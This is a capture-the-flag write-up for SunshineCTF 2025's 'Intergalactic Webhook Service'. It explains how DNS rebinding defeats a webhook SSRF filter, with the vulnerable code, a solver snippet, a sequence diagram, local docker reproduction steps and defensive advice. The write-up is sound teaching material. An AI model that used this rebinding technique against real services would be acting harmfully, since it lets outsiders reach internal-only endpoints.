# Intergalactic Webhook Service: the DNS answer changed between questions

*SunshineCTF 2025 · web*

Webhook features are a familiar SSRF boundary: users submit a URL and the server later connects to it. This service tries to protect itself by resolving the host and rejecting private, loopback, link-local, and reserved addresses. The problem is not the filter. The problem is that the filter and the HTTP client ask DNS separately.

> **Idea:** have a controlled hostname resolve to a public address during registration and trigger-time validation, then resolve to `127.0.0.1` when `requests.post()` opens the connection.

## The check is not the connection

At startup, the application exposes a flag handler only on loopback:

```python
HTTPServer(('127.0.0.1', 5001), FlagHandler).serve_forever()
```

The webhook code validates the URL with `socket.gethostbyname()` and later sends it through Requests:

```python
allowed, reason = is_ip_allowed(url)
if not allowed:
    return jsonify({'error': reason}), 400

resp = requests.post(url, timeout=5, allow_redirects=False)
```

`is_ip_allowed()` returns `False` for private and loopback addresses, but it never pins the approved IP address to the subsequent TCP connection. A hostname is therefore approved in one DNS lookup and connected in another.

There are three lookups in the intended local flow:

| Lookup | Call site | Controlled answer |
| --- | --- | --- |
| 1 | `/register` validation | `8.8.8.8` |
| 2 | `/trigger` validation | `8.8.8.8` |
| 3 | `requests.post()` | `127.0.0.1` |

The first version of my rebinder switched after the registration request. `/trigger` promptly failed its own second validation step with a 400. Following the control flow rather than assuming there was one check made the fix obvious: loopback must be the *third* answer.

## A deliberately tiny local rebinder

[`rebind_dns.py`](rebind_dns.py) is a minimal UDP DNS responder for the lab. It gives the first two questions a public A record and every later question loopback, with TTL zero. [`solve.py`](solve.py) simply registers and triggers:

```python
webhook_url = f"http://{args.host}:5001/flag"
webhook_id = session.post(f"{target}/register", data={'url': webhook_url}).json()['id']
result = session.post(f"{target}/trigger", data={'id': webhook_id}).json()
```

The important request is made by the target, not the solver. Once the third answer is `127.0.0.1`, the target's own HTTP client reaches its loopback-only `/flag` handler and reflects the response in JSON.

```mermaid
sequenceDiagram
    participant S as solve.py
    participant W as webhook service
    participant D as controlled DNS
    participant F as 127.0.0.1:5001
    S->>W: register rebind.test/flag
    W->>D: lookup 1
    D-->>W: public address
    S->>W: trigger saved webhook
    W->>D: lookup 2
    D-->>W: public address
    W->>D: lookup 3
    D-->>W: 127.0.0.1
    W->>F: POST /flag
    F-->>W: flag
```

## Local reproduction and an important flag distinction

The organizer's source is included as [`intergalactic-webhook-service-official-source.tar.gz`](intergalactic-webhook-service-official-source.tar.gz). Its runnable `src/flag.txt` intentionally contains `sun{test}`, so that is what the local image and screenshot return. The archive's top-level `flag.txt` records the historical static CTFd flag; it is not copied into the distributable container source. Treating those as the same file would make the local result look mysteriously wrong.

Extract the source, build the application, and place the app and DNS responder on one Docker network. The application's DNS server must be the responder's container address:

```sh
iws_dir=$(mktemp -d)
tar -xzf intergalactic-webhook-service-official-source.tar.gz -C "$iws_dir"
docker build -t iws-local "$iws_dir/src"

docker network create iws-rebind
docker create --name iws-rebind-dns --user 0 --network iws-rebind \
  python:3.11-slim python /srv/rebind.py
docker cp rebind_dns.py iws-rebind-dns:/srv/rebind.py
docker start iws-rebind-dns
DNS_IP=$(docker inspect -f '{{range.NetworkSettings.Networks}}{{.IPAddress}}{{end}}' iws-rebind-dns)

docker run -d --rm --name iws-local --network iws-rebind --dns "$DNS_IP" \
  -p 31361:8000 iws-local
python3 -m pip install requests
python3 solve.py --url http://127.0.0.1:31361 --host rebind.test
```

![Local end-to-end rebinding run against the unmodified distributable image.](images/local-solver-run.png)

The correct defensive pattern is to resolve once, validate every returned address, and connect to the validated address rather than asking the resolver again. In production, a hardened HTTP client also needs redirect controls, an egress policy, and validation at the connection boundary—not just a preflight hostname check.

The original material is published in the [SunshineCTF 2025 archive](https://github.com/SunshineCTF/SunshineCTF-2025-Public/tree/main/Web/Intergalactic_Webhook_Service). This is a local reproduction of a retired CTF challenge, not guidance or a claim against a live service.
